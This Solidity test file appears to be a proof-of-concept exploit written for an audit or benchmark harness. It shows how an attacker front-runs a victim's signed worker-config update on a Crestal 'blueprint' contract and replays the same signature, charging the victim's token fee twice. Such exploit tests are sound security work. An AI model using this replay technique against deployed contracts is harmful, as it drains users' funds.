// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_456_L01_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    uint256 constant COST = 100e18;
    address victim;
    address attacker;
    bytes32 requestID;
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER = "app.crestal.network";
    string constant UPDATED = "updatedConfig";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup();
        bytes memory sig = _signUpdate();

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker front-runs the victim's pending signed update.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, UPDATED, sig
        );
        assertEq(beforeBal - mockToken.balanceOf(victim), COST, "attacker did not drain victim fee");

        // Victim's later transaction replays the same signature and pays again.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, UPDATED, sig
        );
        assertEq(beforeBal - mockToken.balanceOf(victim), 2 * COST, "replay did not double charge");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, PROPOSAL, dummyAddress, SERVER, address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
